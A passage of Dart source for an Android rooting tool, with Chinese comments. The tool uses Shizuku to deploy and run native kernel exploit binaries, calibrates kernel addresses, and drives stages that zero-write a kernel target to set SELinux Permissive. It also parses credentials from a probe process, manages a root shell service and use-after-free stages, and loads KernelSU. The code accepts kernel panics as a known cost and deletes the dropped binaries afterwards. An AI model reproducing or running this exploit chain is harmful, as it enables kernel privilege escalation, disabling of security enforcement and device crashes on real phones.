    // 注意：不能用 `pkill -f x645` —— 会匹配到承载它的 `sh -c` 自身，导致后续 pkill 不执行，
    // pc/pc_run 存活并继续占用 perf fd、污染下一轮。用 -x 精确匹配进程名，并拆成多条独立命令。
    await ShizukuShell.run('pkill -9 -x x645 2>/dev/null');
    await ShizukuShell.run('pkill -9 -x pc 2>/dev/null');
    await ShizukuShell.run('pkill -f "[p]c_run"');
    await ShizukuShell.run('rm -f $workDir/probe.log');
    _log('[stop] 已清理 x645 / pc');
    await restoreOptions();   // 手动停止也要把常亮/超时等还原
    notifyListeners();
  }

  // ---------------------------------------------------------------- 各阶段

  Future<void> _run64560Env() async {
    _stage(StageId.env, StageStatus.running, detail: '检查 Shizuku…');
    // 上次 panic 遗留的设置快照：先把系统设置还原，再开始新一轮
    await restoreLeftoverOptions();
    phase = '环境检查';
    shizukuOk = await ShizukuShell.checkPermission();
    if (!shizukuOk) {
      shizukuOk = await ShizukuShell.requestPermission();
    }
    if (!shizukuOk) {
      _stage(StageId.env, StageStatus.failed, detail: 'Shizuku 未授权');
      lastError = 'Shizuku 未授权';
      _advice();
      _stop = true;
      return;
    }
    _log('[env] Shizuku OK, boot_id=$bootId');

    // ---------------- 环境预检：KernelSU 管理器 / su / 目录 ----------------
    // 为什么放最前面：⑦ 加载模块只要 10s，但 ⑧ 的 su 是**管理器**释放的。
    // 管理器没装时整条链跑到 ⑧ 才失败（3–6 分钟白跑），所以这里先拦。
    _stage(StageId.env, StageStatus.running, detail: '预检 KernelSU 管理器…');
    await _preflight();
    if (_stop) return;

    _stage(StageId.env, StageStatus.running, detail: '部署资产…');

    // 755：属主是 shell（可写），其他 App 不可替换（否则任何 App 都能替换 ksupatch/ksu_template 实现提权）
    final r = await ShizukuShell.run(
        'mkdir -p $workDir && chmod 755 $workDir && echo MKDIR_OK');
    _log('[env] mkdir rc=${r.code} ${r.all}');
    if (r.code != 0 || !r.out.contains('MKDIR_OK')) {
      _stage(StageId.env, StageStatus.failed, detail: '目录不可写');
      return;
    }
    // 原生件在 APK 里以 gzip 存放（省 ~2MB 体积），部署时解压
    const assets = {
      'assets/x645.gz': 'x645',
      'assets/pc.gz': 'pc',
      'assets/module.ko': 'module.ko',
      'assets/ml2.gz': 'ml2',
      'assets/ksupatch.gz': 'ksupatch',
      'assets/ksu_template.ko.gz': 'ksu_template.ko',
      'assets/koquery.gz': 'koquery',
      'assets/kallsyms_6.12.58.bin.gz': 'ksyms.bin.gz',
    };
    for (final e in assets.entries) {
      if (_stop) return;
      try {
        Uint8List bytes;
        if (e.key == 'assets/ksu_template.ko.gz' && ksuTemplateBytes != null) {
          // 新方向（PR #24）：模板是运行期按管理器版本解析/校验出来的（缓存/上传），
          // 不再读 APK 里写死的 assets/ksu_template.ko.gz
          bytes = ksuTemplateBytes!;
        } else {
          final data = await rootBundle.load(e.key);
          bytes = data.buffer.asUint8List();
          if (e.key.endsWith('.gz')) {
            bytes = Uint8List.fromList(gzip.decode(bytes));
          }
        }
        if (e.value == 'module.ko') {
          bytes = _uniqueModuleName(bytes);
          try {
            bytes = _patchModuleAlias(bytes, calib.selinuxAliasHex);
          } catch (e) {
            // 别名改写是非必需步骤（模块内置本机型常量）；失败不应阻断整链
            _log('[env] 模块别名改写失败（改用内置常量）：$e');
          }
        }
        // 资产已在位且 md5 一致 ⇒ 不重复写（慢链路下省时间；校准仍会跑）。
        // ★ 只比大小不够：同大小不同内容（如 ml2 新旧构建都是 645760B）会被跳过，
        //   设备上会一直留着旧二进制 ⇒ 改为比内容 md5。
        final wantMd5 = md5.convert(bytes).toString();
        if (assetsReady) {
          final st = await ShizukuShell.run(
              'md5sum $workDir/${e.value} 2>/dev/null | cut -c1-32');
          final have =
              RegExp(r'[0-9a-f]{32}').firstMatch(st.out)?.group(0) ?? '';
          if (have == wantMd5) {
            _log(
                '[env] ${e.value} 已存在且 md5 一致（${(bytes.length / 1024).toStringAsFixed(0)}KB）跳过写入');
            continue;
          }
          if (have.isNotEmpty) {
            _log('[env] ${e.value} 内容有变化（md5 $have → $wantMd5）⇒ 重写');
          }
        }
        final w = await ShizukuShell.run(
          'cat > $workDir/${e.value} && chmod 755 $workDir/${e.value} && '
          'wc -c < $workDir/${e.value} && echo SIZE_END',
          stdin: bytes,
          timeoutMs: 180000,
        );
        final szm = RegExp(r'(\d+)\s*SIZE_END').firstMatch(w.out);
        final wroteOk =
            szm != null && int.tryParse(szm.group(1)!) == bytes.length;
        if (w.code != 0 || !wroteOk) {
          _stage(StageId.env, StageStatus.failed, detail: '写入 ${e.value} 失败');
          _log(
              '[env] ${e.value}: rc=${w.code} 期望 ${bytes.length}B 实际 ${szm?.group(1) ?? "?"}B ${w.all}');
          return;
        }
        _log(
            '[env] ${e.value} ✓ (${(bytes.length / 1024).toStringAsFixed(0)}KB)');
      } catch (ex) {
        _stage(StageId.env, StageStatus.failed, detail: 'asset ${e.key} 读取失败');
        _log('[env] $ex');
        return;
      }
    }
    // ★ 资产已就位（koquery 可执行），此时再校准：CRC / BTF / iomem 才拿得到
    await _ensureCalibrated();

    if (!calib.kernelKnown) {
      _stage(StageId.env, StageStatus.failed,
          detail: '未知内核：${calib.kernelVersion}（需手填物理基址或提供 boot.img）');
      lastError = '未知内核 ${calib.kernelVersion}：请到 选项→校准→「手填物理基址」'
          '填入该内核的物理基址（或提供 boot.img 推导），确认后再运行';
      _stop = true;
      _advice();
      return;
    }
    _stage(StageId.env, StageStatus.ok,
        detail: '资产已部署 · 内核 ${calib.kernelVersion}（${_kernelSourceText()}）');
    // 排障基线：版本 / 零写落点 / 设备指纹 / KSU 管理器与 su 现状
    _log('[diag:env] ver=$kAppVersion params=${optParamSet.name}(PRE_PIPES=$prePipes) '
        'zero=${calib.selinuxZeroTargetHex} '
        'alias=${calib.selinuxAliasHex} phys=0x${calib.physBase.toRadixString(16)}');
    await _diag('env');
    _advice();
  }

  /// 自上而下探测设备现状：先从“最终目标”往回判，命中就一路跳过前面的步骤。
  Future<void> detectStatus() async {
    // 选项还没读完（loadOptions 未完成）⇒ 先不探：此时各开关还是默认值，结论不可信；
    // 读完选项后由界面重探一次（见 main.dart _bootOptions）
    if (!_optionsLoaded) return;
    // 先看有没有上次 panic 遗留的设置快照（有就还原掉，别让用户的超时/常亮一直停在工具值）
    await restoreLeftoverOptions();
    skipReason.clear();
    alreadyRooted = false;
    if (route == ChainRoute.c98260) {
      await _detectStatus98260();
      return;
    }
    final r = await ShizukuShell.run(
        'KSUV_CACHE="\${ksuAppVersion}"; export KSUV_CACHE; '
        r'echo ENF=$(getenforce 2>/dev/null);'
        r' echo KSU=$(grep -c "^kernelsu" /proc/modules 2>/dev/null || echo 0);'
        r' echo MODS=$(grep -cE "^(pwnm|pwn3|pwnf)" /proc/modules 2>/dev/null || echo 0);'
        r' echo ASSET=$(ls /data/local/tmp/rk/x645 /data/local/tmp/rk/pc /data/local/tmp/rk/ksupatch /data/local/tmp/rk/ml2 2>/dev/null | wc -l);'
        r' echo SUC=$(timeout 4 su -c id -u 2>/dev/null | tr -dc 0-9 | head -c 1);'
        r' echo UID=$(id -u);'
        // 轻量判断：pm path 比 "pm list packages | grep"（要枚举全部包）快一个量级
        r' echo KSUAPP=$([ -n "$(pm path me.weishu.kernelsu 2>/dev/null)" ] && echo 1 || echo 0);'
        r' echo KSUDIR=$(ls -d /data/adb/ksu 2>/dev/null | head -1);'
        r' echo SUWHICH=$(command -v su 2>/dev/null || ls /data/adb/ksu/bin/su 2>/dev/null || echo);'
        // dumpsys package 很重（binder + 枚举），只在还没拿到版本时查一次；一次取 versionName + versionCode
        r' KSU_DUMP=$([ -z "$KSUV_CACHE" ] && dumpsys package me.weishu.kernelsu 2>/dev/null);'
        r' echo KSUV=$(echo "$KSU_DUMP" | sed -n "s/.*versionName=//p" | head -1);'
        r' echo KSUVC=$(echo "$KSU_DUMP" | sed -n "s/.*versionCode=//p" | head -1);'
        r' echo RESET=$(getprop sys.resettype 2>/dev/null);'
        r' echo LASTB=$(getprop sys.boot.reason.last 2>/dev/null);');
    // ↓ 供 preflight 与界面使用
    ksuAppInstalled = (RegExp(r'^KSUAPP=(\d+)', multiLine: true)
                .firstMatch(r.out)
                ?.group(1) ??
            '0') !=
        '0';
    ksuDirReady = RegExp(r'^KSUDIR=/', multiLine: true).hasMatch(r.out);
    suPath = RegExp(r'^SUWHICH=(\S+)', multiLine: true)
            .firstMatch(r.out)
            ?.group(1) ??
        '';
    ksuAppVersion = normalizeKsuVersionName(
        RegExp(r'^KSUV=(.*)$', multiLine: true).firstMatch(r.out)?.group(1) ??
            '');
    ksuAppVersionCode = parseKsuVersionCode(
        RegExp(r'^KSUVC=(.*)$', multiLine: true).firstMatch(r.out)?.group(1) ??
            '');
    lastResetType =
        RegExp(r'^RESET=(\S+)', multiLine: true).firstMatch(r.out)?.group(1) ?? '';
    if ((lastResetType.toLowerCase().contains('panic') ||
            lastResetType.toLowerCase().contains('abnormal')) &&
        lastResetType != _loggedResetType) {
      _loggedResetType = lastResetType;
      _log('[status] 上次重启类型=$lastResetType（kernel panic ⇒ 命中后落地失败，属已知代价）');
    }
    final m = <String, String>{};
    for (final line in r.out.split('\n')) {
      final i = line.indexOf('=');
      if (i > 0) m[line.substring(0, i).trim()] = line.substring(i + 1).trim();
    }
    final enf = m['ENF'] ?? '';
    final ksu = int.tryParse(m['KSU'] ?? '0') ?? 0;
    final mods = int.tryParse(m['MODS'] ?? '0') ?? 0;
    final asset = int.tryParse(m['ASSET'] ?? '0') ?? 0;
    final suc = (m['SUC'] ?? '') == '0';

    // ① 终局：su 已可用 ⇒ 已经越狱，整条链一步都不用跑
    if (suc) {
      alreadyRooted = true;
      for (final id in StageId.values) {
        skipReason[id] = '已越狱（su 可用），无需操作';
      }
      devState = '已越狱 · su 可用（${suPath.isEmpty ? "PATH" : suPath}）· '
          'KSU ${ksu > 0 ? "已加载" : "未加载"}';
      phase = '已越狱成功（无需操作）';
      if (devState != _loggedDevState) {
        _loggedDevState = devState;
        _log('[status] $devState');
        _log('[status] 已越狱：全部阶段视为完成');
      }
      for (final id in StageId.values) {
        _stage(id, StageStatus.skipped, detail: '已越狱（su 可用）');
      }
      _advice();
      notifyListeners();
      return;
    }

    // ② 有 root 模块但 KSU 未加载 ⇒ 从 ⑥ 起（①–⑤ 全部满足）
    if (mods > 0 && ksu == 0) {
      for (final id in const [
        StageId.env,
        StageId.permissive,
        StageId.probe,
        StageId.phase1,
        StageId.phase2,
        StageId.root,
      ]) {
        skipReason[id] = '已有 root 模块（pwn*）在运行';
      }
    }

    // ③ 单项满足即可跳过
    if (enf == 'Permissive' && !skipReason.containsKey(StageId.permissive)) {
      skipReason[StageId.permissive] = 'SELinux 已是 Permissive';
    }
    assetsReady = asset >= 4; // 资产已在位：_run64560Env 里跳过重复写入，但校准照跑
    if (mods > 0 && ksu == 0) {
      for (final id in const [
        StageId.env,
        StageId.permissive,
        StageId.probe,
        StageId.phase1,
        StageId.phase2,
        StageId.root,
      ]) {
        _stage(id, StageStatus.skipped, detail: '已有 root 模块（pwn*）');
      }
      phase = '已有 root，待加载 KernelSU';
    }
    if (ksu > 0) {
      skipReason[StageId.ksu] = 'KernelSU 已加载';
      if (skipReason.containsKey(StageId.root)) {
        skipReason[StageId.root] = '已有 root 模块在运行（kernelsu 已加载）';
      }
    }

    health['E'] = enf;
    health['G'] = '$mods';
    health['K'] = '$ksu';
    health['A'] = '$asset';
    health['S'] = suc || suPath.isNotEmpty ? '1' : '0';
    devState = composeDevState();
    if (devState != _loggedDevState) {
      _loggedDevState = devState;
      _log('[status] $devState');
    }
    if (ksuAppInstalled && ksuAppVersion.isNotEmpty) {
      final cur = 'v$ksuAppVersion（${ksuAppVersionCode ?? '?'}）';
      if (ksuTemplateVersionLabel.isNotEmpty &&
          ksuTemplateVersionCode != ksuAppVersionCode) {
        _log('[status] ⚠ KernelSU 管理器 $cur 与当前 LKM 模板（${ksuTemplateVersionLabel}）不一致：'
            '下次预检/点开始会要求按管理器版本重新获取模板');
      }
    }
    final skipLine = skipReason.keys.map((k) => k.name).join("、");
    if (skipLine.isNotEmpty && skipLine != _loggedSkip) {
      _loggedSkip = skipLine;
      _log('[status] 可跳过：$skipLine');
    }
    notifyListeners();
  }

  /// 98260 路线的「现状」探测（字段与 64560 的 detectStatus 一致，便于状态条复用）
  Future<void> _detectStatus98260() async {
    final assetFiles = k98260Assets.map((a) => a.path).join(' ');
    final r = await ShizukuShell.run(
        r'echo ENF=$(getenforce 2>/dev/null);'
        r' echo KSU=$(grep -c "^kernelsu " /proc/modules 2>/dev/null || echo 0);'
        r' echo MODS=$(grep -cE "^pwn" /proc/modules 2>/dev/null || echo 0);'
        ' echo ASSET=\$(ls $assetFiles 2>/dev/null | wc -l);'
        r' echo SUC=$(timeout 4 su -c id -u 2>/dev/null | tr -dc 0-9 | head -c 1);'
        r' echo UID=$(id -u);'
        r' echo KSUAPP=$([ -n "$(pm path me.weishu.kernelsu 2>/dev/null)" ] && echo 1 || echo 0);'
        r' echo KSUDIR=$(ls -d /data/adb/ksu 2>/dev/null | head -1);'
        r' echo SUWHICH=$(command -v su 2>/dev/null || ls /data/adb/ksu/bin/su 2>/dev/null || echo);'
        r' echo RESET=$(getprop sys.resettype 2>/dev/null);'
        r' echo LOAD=$(cut -d" " -f1 /proc/loadavg 2>/dev/null);');
    ksuAppInstalled = (RegExp(r'^KSUAPP=(\d+)', multiLine: true)
                .firstMatch(r.out)
                ?.group(1) ??
            '0') !=
        '0';
    ksuDirReady = RegExp(r'^KSUDIR=/', multiLine: true).hasMatch(r.out);
    suPath = RegExp(r'^SUWHICH=(\S+)', multiLine: true)
            .firstMatch(r.out)
            ?.group(1) ??
        '';
    lastResetType =
        RegExp(r'^RESET=(\S+)', multiLine: true).firstMatch(r.out)?.group(1) ?? '';
    final m = <String, String>{};
    for (final line in r.out.split('\n')) {
      final i = line.indexOf('=');
      if (i > 0) m[line.substring(0, i).trim()] = line.substring(i + 1).trim();
    }
    final enf = m['ENF'] ?? '';
    final ksu = int.tryParse(m['KSU'] ?? '0') ?? 0;
    final mods = int.tryParse(m['MODS'] ?? '0') ?? 0;
    final asset = int.tryParse(m['ASSET'] ?? '0') ?? 0;
    final suc = (m['SUC'] ?? '') == '0';
    assetsReady = asset >= k98260Assets.length;

    // 终局：su 已可用 ⇒ 已越狱，整条链不用跑
    if (suc) {
      alreadyRooted = true;
      final ids = routeStages[ChainRoute.c98260]!;
      for (final id in ids) {
        skipReason[id] = '已越狱（su 可用），无需操作';
        _stage(id, StageStatus.skipped, detail: '已越狱（su 可用）');
      }
      devState = '已越狱 · su 可用'
          '${suPath.isEmpty ? '' : '（$suPath）'} · KSU ${ksu > 0 ? '已加载' : '未加载'}';
      phase = '已越狱成功（无需操作）';
      _log('[status] $devState');
      _advice();
      notifyListeners();
      return;
    }
    // kernelsu 已在 /proc/modules（但 su 还不可用）⇒ 本 boot 已跑过 98260 链的 KSU 段
    if (ksu > 0) {
      for (final id in const [StageId.uaf, StageId.cap16, StageId.ksu]) {
        skipReason[id] = 'KernelSU 已加载（本 boot 已跑过 98260 链）';
        _stage(id, StageStatus.skipped, detail: 'KernelSU 已加载');
      }
      phase = 'KernelSU 已加载（待 su 验证）';
    }
    health['E'] = enf;
    health['G'] = '$mods';
    health['K'] = '$ksu';
    health['A'] = '$asset';
    health['S'] = suPath.isNotEmpty ? '1' : '0';
    health['L'] = m['LOAD'] ?? '';
    devState = composeDevState();
    _log('[status] $devState');
    notifyListeners();
  }

  /// 校准（若需要）：首次 / 换 boot / 有失败项；本 boot 已校准则直接跳过
  Future<void> _ensureCalibrated() async {
    try {
      final saved = await Calibration.load();
      calib.applyFrom(saved);
      final curBoot =
          (await ShizukuShell.run('cat /proc/sys/kernel/random/boot_id'))
              .out
              .trim();
      final need = calib.vermagic.isEmpty ||
          calib.items.isEmpty ||
          (saved.bootId.isNotEmpty &&
              curBoot.isNotEmpty &&
              saved.bootId != curBoot) ||
          calib.items.any((e) => !e.ok);
      if (!need) {
        _log('[calib] 使用已保存校准（同 boot）：内核=${calib.kernelVersion} '
            'phys=0x${calib.physBase.toRadixString(16)} alias=${calib.selinuxAliasHex}');
        return;
      }
      _log(calib.vermagic.isEmpty ? '[calib] 首次运行，自动校准…' : '[calib] 需要重新校准…');
      await calib.detect(log: _log);
      final bad = calib.items.where((e) => !e.ok).length;
      _log('[calib] 内核=${calib.kernelVersion} 基址来源=${_kernelSourceText()} '
          'phys=0x${calib.physBase.toRadixString(16)} alias=${calib.selinuxAliasHex}');
      _log('[calib] 完成：${calib.items.length - bad}/${calib.items.length} 项通过'
          '${bad > 0 ? "（失败项见 选项→重新校准）" : ""}');
    } catch (e) {
      _log('[calib] 校准异常（用默认值）：$e');
    }
  }

  /// 所有阶段是否都处于「完成或已满足跳过」——用于界面显示完成态
  bool get allDoneOrSkipped => stages.every(
      (s) => s.status == StageStatus.ok || s.status == StageStatus.skipped);

  bool statusOkOrSkipped(StageId id) {
    final st = _byId[id]!.status;
    return st == StageStatus.ok || st == StageStatus.skipped;
  }

  String _kernelSourceText() {
    switch (calib.kernelSource) {
      case 'builtin':
        return '内置记录';
      case 'custom':
        return '自定义记录';
      case 'iomem':
        return 'iomem 探测';
      default:
        return '未知';
    }
  }

  Future<void> _run64560Permissive() async {
    final s = _byId[StageId.permissive]!;
    _stage(StageId.permissive, StageStatus.running);
    phase = 'permissive';
    await _killStrays(withPc: true);
    for (var run = 0; run < 4 && !_stop; run++) {
      s.runs++;
      await ShizukuShell.run(_prepCmd());
      final logPath = '$workDir/s0_${_ts()}.log';
      final env = x645StageEnv(
        stageFrom: 0,
        stageTo: 1,
        tries: 4,
        prePipes: prePipes,
        logPath: logPath,
        // P645_LEFT 与 P645_FORCE_LEFT 必须同时给：载荷构造 fake_node 时读的是
        // P645_LEFT（符号 g_left_arg），g_force_left 要更晚才回填进同一个字段，
        // 只给 FORCE_LEFT 时 fake_node.left 可能是 0，`mode=4` 就走 rb_left==0 的
        // case1 分支 ⇒ 判据通过但内核零写入。细节与真机 A/B 见 CHANGELOG「未发布」。
        extra: 'P645_LEFT=${calib.selinuxZeroTargetHex} '
            'P645_FORCE_LEFT=${calib.selinuxZeroTargetHex} ',
      );
      // 环境探针（温度闸已在 env 统一预检 _preflight 里做过一次）
      if (!await _ensureAwake()) {
        _log('[wake] 屏幕唤不醒，放弃本轮（doze 状态下打必亏）');
        _stop = true;
        return;
      }
      await _killBackground('permissive');
      await _envProbe('permissive');
      await _shotMeta('permissive');
      _log('[permissive] run ${run + 1}: 开打（约 30–60s）'
          ' 参数集=${optParamSet.name}（PRE_PIPES=$prePipes）');
      final r = await ShizukuShell.run(
        'cd $workDir && chmod 755 x645 && $env ./x645 2>&1; echo "RC=\$?"',
        timeoutMs: 300000,
      );
      _log(r.all);
      final lg = await ShizukuShell.run('cat $logPath 2>/dev/null');
      _countTries(lg.out);
      final enf = await ShizukuShell.run('getenforce');
      if (enf.out.trim() == 'Permissive') {
        s.hits = s.hits == 0 ? 1 : s.hits;
        _stage(StageId.permissive, StageStatus.ok, detail: '已 permissive');
        _advice();
        return;
      }
      if (await _rebooted()) {
        _stage(StageId.permissive, StageStatus.failed, detail: '设备重启');
        lastError = '设备已重启（命中后延迟 panic）。等桌面恢复后点「重启」做一次正常重启，再重新运行';
        _stop = true;
        return;
      }
      _advice();
    }
    _stage(StageId.permissive, StageStatus.failed, detail: 'permissive 未成功');
    lastError = 'permissive 未成功';
    _advice();
  }

  /// 成功后清理：停 root shell 服务、删掉落盘的原生件与临时/证据文件。
  /// 注意：已 insmod 的模块不受影响；下次运行会在 env 阶段重新部署。
  Future<void> cleanupAfterSuccess() async {
    if (!optCleanup) {
      _log('[clean] 已关闭"成功后清理"，跳过');
      return;
    }
    _log('[clean] 清理残留：停 root shell / 删原生件与临时文件…');
    if (route == ChainRoute.c98260) {
      // 98260：杀掉 rk98260 / rk98260_run.sh；删掉部署的二进制与 KSU 件（日志保留）
      // ★ §178：**有 pending 僵尸时拒绝 pkill rk98260** —— 成功后它常驻 park 是故意的
      //   （持有 pending 僵尸，不让 init 收尸）；一 kill 就扣 panic 扳机。此时只删落盘件、
      //   保留 rk98260 常驻到重启（已 insmod 的模块不受影响）。
      if (await _hasPendingZombie98260()) {
        _log('[clean] ⚠ 日志里有 pending 僵尸 ⇒ 拒绝 pkill rk98260（§178）；'
            'rk98260 常驻 park 持有僵尸，请直接重启设备清除（日志保留）');
      } else {
        await ShizukuShell.run('pkill -9 -x rk98260 2>/dev/null');
        await ShizukuShell.run('pkill -9 -f "[r]k98260_run.sh" 2>/dev/null');
      }
      final r = await ShizukuShell.run(
          'rm -f $k98260Bin $k98260RunSh $k98260KoPatch $k98260Tiny $k98260FinitKo '
          '$k98260KsuReadyKo $k98260KsuTemplate $k98260Syms $k98260Ksud $k98260LibAdbRoot '
          '2>/dev/null; '
          'ls $workDir 2>/dev/null | tr "\n" " "; echo; echo CLEAN_OK');
      _log('[clean] 剩余：${r.out.split('\n').first}');
      return;
    }
    // ① 停掉 5556 root shell 服务（候选进程会 fork 一个常驻服务）
    await ShizukuShell.run('pkill -9 -x pc 2>/dev/null');
    await ShizukuShell.run('pkill -9 -x x645 2>/dev/null');
    // ② 删临时产物（保留 workDir 下的日志到清理前先不删，便于排查）
    final r = await ShizukuShell.run(
        'rm -f /tmp/ksyms.txt /tmp/kt*.ko /data/local/tmp/kt*.ko '
        '/data/local/tmp/ROOTED_* /data/local/tmp/shizuku.log 2>/dev/null; '
        'rm -rf $workDir/pc $workDir/x645 $workDir/ml2 $workDir/ksupatch '
        '$workDir/koquery $workDir/ksu_template.ko $workDir/ksu_run.ko '
        '$workDir/module.ko $workDir/ksyms.bin.gz 2>/dev/null; '
        'ls $workDir 2>/dev/null | tr "\n" " "; echo; echo CLEAN_OK');
    _log('[clean] 剩余（仅日志）：${r.out.split('\n').first}');
  }

  /// 软重启：只重启 Android 框架（zygote/system_server），不动内核
  /// —— KSU 模块还在、SELinux 状态保留，但 App 列表/管理器状态会刷新
  Future<bool> softReboot() async {
    softRebootTried = true;
    _log('[soft] 尝试软重启（ctl.restart zygote）…');
    // 有 root 时优先用 root 通道，成功率更高
    var r = await ShizukuShell.run(
        'su -c "setprop ctl.restart zygote; echo SOFT_OK" 2>&1 | tail -2');
    if (!r.out.contains('SOFT_OK')) {
      r = await ShizukuShell.run('setprop ctl.restart zygote; echo SOFT_OK2');
    }
    final ok = r.out.contains('SOFT_OK');
    _log('[soft] ${ok ? '已发出软重启' : '软重启被拒（${r.all.trim()}）'}');
    if (!ok) {
      _log('[soft] 回退：正常重启（点右上角「重启」，或这里的 reboot）');
    }
    notifyListeners();
    return ok;
  }

  /// 设备健康 / slab 检查（温度、唤醒、内存、posix_timers_cache、cred_jar、SELinux）
  Future<void> refreshHealth({bool force = false}) async {
    // 跑链期间一律不读（slabinfo/dumpsys 都会干扰竞态）；只有显式 force 的一次性调用例外
    if (running && !force) return;
    // 温度直读（一次性刷新时也要有值，不能等 2s 定时器）
    final dip = readTempMc();
    if (dip > 0) health['T'] = '$dip';
    // 资产在位探测：64560 = 4 件；98260 = 9 件（§177：全部在 /data/local/tmp/rk/）
    final assetFiles = route == ChainRoute.c98260
        ? k98260Assets.map((a) => a.path).join(' ')
        : '$workDir/x645 $workDir/pc $workDir/ksupatch $workDir/ml2';
    final r = await ShizukuShell.run(
        // 温度走直读（readTempMc），这里不再读
        'echo "W=\$(dumpsys power 2>/dev/null | grep -m1 mWakefulness= | cut -d= -f2)";'
        // 内存显示改成「可用/总」（原来 free 的 $3/$2 是已用/总，14858/15011 看着像要爆）
        // 内存显示「可用/总」，按 GB 取整（原来是 free 的已用/总，看着像要爆）
        'echo "M=\$(( \$(grep -m1 MemAvailable /proc/meminfo | tr -s " " | cut -d" " -f2) / 1048576 ))G/\$(( \$(grep -m1 MemTotal /proc/meminfo | tr -s " " | cut -d" " -f2) / 1048576 ))G";'
        'echo "P=\$(grep -m1 posix_timers_cache /proc/slabinfo 2>/dev/null | awk \'{print \$2\"/\"\$3}\')";'
        'echo "C=\$(grep -m1 \"^cred_jar\" /proc/slabinfo 2>/dev/null | awk \'{print \$2\"/\"\$3}\')";'
        'echo "E=\$(getenforce 2>/dev/null)"'
        '; echo "G=\$(grep -cE \"^pwn\" /proc/modules 2>/dev/null || echo 0)"'
        '; echo "K=\$(grep -c \"^kernelsu\" /proc/modules 2>/dev/null || echo 0)"'
        '; echo "A=\$(ls $assetFiles 2>/dev/null | wc -l)"'
        '; echo "S=\$(command -v su >/dev/null 2>&1 && echo 1 || ([ -x /data/adb/ksud ] && echo 1) || echo 0)"');
    var changed = false;
    for (final line in r.out.split('\n')) {
      final i = line.indexOf('=');
      if (i <= 0) continue;
      final k = line.substring(0, i).trim();
      final v = line.substring(i + 1).trim();
      if (k == 'T' ||
          k == 'W' ||
          k == 'M' ||
          k == 'P' ||
          k == 'C' ||
          k == 'E' ||
          k == 'G' ||
          k == 'K' ||
          k == 'A' ||
          k == 'S') {
        if (health[k] != v) {
          health[k] = v;
          changed = true;
        }
      }
    }
    if (r.via.isNotEmpty && shizukuVia != r.via) {
      shizukuVia = r.via;
      _log(
          '[env] Shizuku 接口: ${r.via == 'api' ? 'Shizuku.newProcess' : 'AIDL newProcess'}');
      changed = true;
    }
    // 拿到数据说明 Shizuku 通了 ⇒ 打开 App 后就能开始轮询（之前只有 start() 里才置位）
    if (r.via.isNotEmpty && !shizukuOk) shizukuOk = true;
    // 「现状」那行也跟着 5s 刷新（和温度同一节奏）
    if (health['E'] != null) {
      final ds = composeDevState();
      if (ds != devState) {
        devState = ds;
        changed = true;
      }
    }
    // 每 5s 轮询时值通常不变，没必要刷新整屏
    if (changed) notifyListeners();
  }

  /// 「现状」那一行的文字（detectStatus 与 5s 轮询共用）
  ///
  /// 只依赖 health 里的轻量字段（E/G/K/A/S）与探测到的管理器信息，
  /// 所以可以每 5 秒算一次，不会像 pm list packages 那样重。
  String composeDevState() {
    final enf = (health['E'] ?? '').trim();
    final pwn = int.tryParse((health['G'] ?? '0').trim()) ?? 0;
    final ksu = int.tryParse((health['K'] ?? '0').trim()) ?? 0;
    final asset = int.tryParse((health['A'] ?? '0').trim()) ?? 0;
    final hasSu = (health['S'] ?? '0').trim() == '1';
    final ksuAppText = ksuAppInstalled
        ? 'KSU 管理器 ${ksuAppVersion.isEmpty ? "已装" : "v$ksuAppVersion${ksuAppVersionCode == null ? '' : '（$ksuAppVersionCode）'}"}'
        : 'KSU 管理器 未装';
    return [
      if (enf.isEmpty) 'SELinux=?' else 'SELinux=$enf',
      if (ksu > 0)
        'KSU 已加载'
      else if (pwn > 0)
        'root 模块已加载 · KSU 未加载'
      else
        'KSU 未加载',
      ksuAppText,
      hasSu ? 'su 可用${suPath.isEmpty ? "" : "（$suPath）"}' : 'su 不可用',
      '资产 $asset/$assetTotal',
      if (lastResetType.toLowerCase().contains('panic')) '上次=panic 重启',
    ].join(' · ');
  }

  /// 一次性刷新（重）：健康条 + detectStatus
  ///
  /// 触发时机：打开 App、Shizuku 授权成功、切回前台、跑完一轮后。
  /// **跑链期间直接 return** —— 运行时的检测逻辑回到 v1.0.16（不做 detectStatus / slabinfo），
  /// 因为 v1.0.17 曾用 3s/5s 定时器在竞态窗口里跑这些重活，把 panic 率从 12% 推到 100%。
  Future<void> refreshStatus({bool withDetect = true}) async {
    if (running) return; // 跑链期间一律不探测
    await refreshHealth(force: true);
    if (withDetect) {
      try {
        await detectStatus();
      } catch (_) {}
    }
  }

  /// 空闲期：每 5 秒刷新状态；**跑链期间完全不刷**（运行时的行为回到 v1.0.16：
  /// 只有开打前的一次温度闸 + 20s 心跳的 prep，不做 detectStatus/slabinfo 这类重活）。
  void startHealthPolling() {
    _healthTimer?.cancel();
    refreshStatus(); // 先立刻刷一次
    var tick = 0;
    // 频率照参考实现：**2 秒一拍**；温度直读文件（零开销），
    // 每 5 拍（10 秒）才走一次 shell 读 slab/内存/唤醒/SELinux。
    _healthTimer = Timer.periodic(const Duration(seconds: 2), (_) async {
      if (running) return;               // 跑链期间完全暂停读取（参考实现也是"已暂停读取"）
      tick++;
      // 每拍：温度直读
      final t = readTempMc();
      if (t > 0 && health['T'] != '$t') {
        health['T'] = '$t';
        notifyListeners();
      }
      if (tick % 5 != 0) return;         // 10s 才做一次重活
      if (_healthBusy) return;
      _healthBusy = true;
      try {
        if (!shizukuOk) {
          final ok = await ShizukuShell.checkPermission();
          if (!ok) return;
          shizukuOk = true;
          _log('[health] Shizuku 已授权，开始每 2s 读温度 / 每 10s 读 slab');
        }
        await refreshHealth();           // shell 部分（slab/内存/唤醒/SELinux/模块/su/资产）
      } catch (_) {
      } finally {
        _healthBusy = false;
      }
    });
  }

  void stopHealthPolling() {
    _healthTimer?.cancel();
    _healthTimer = null;
  }

  Future<bool> _rebooted() async {
    final b = await _bootId();
    if (b.isNotEmpty && bootId.isNotEmpty && b != bootId) {
      bootId = b;
      _rebootSeenInRun = true;   // 本轮遇到过重启 ⇒ 冷却时间加倍（180s）
      return true;
    }
    return false;
  }

  Future<void> _run64560Probe() async {
    _stage(StageId.probe, StageStatus.running);
    phase = '候选进程';
    for (var run = 0; run < 3 && !_stop; run++) {
      final r = await ShizukuShell.run(
          'cd $workDir && rm -f probe.log && chmod 755 pc module.ko && '
          'pkill -9 -x pc 2>/dev/null; '
          'nohup setsid ./pc ${calib.tracepointId} 14 $workDir/module.ko > $workDir/probe.log 2>&1 < /dev/null & echo started');
      _log('[probe] ${r.all}');
      await _sleep(6000);
      final cat = await ShizukuShell.run('cat $workDir/probe.log');
      List<BigInt> creds;
      try {
        creds = _parseCreds(cat.out);
      } catch (e) {
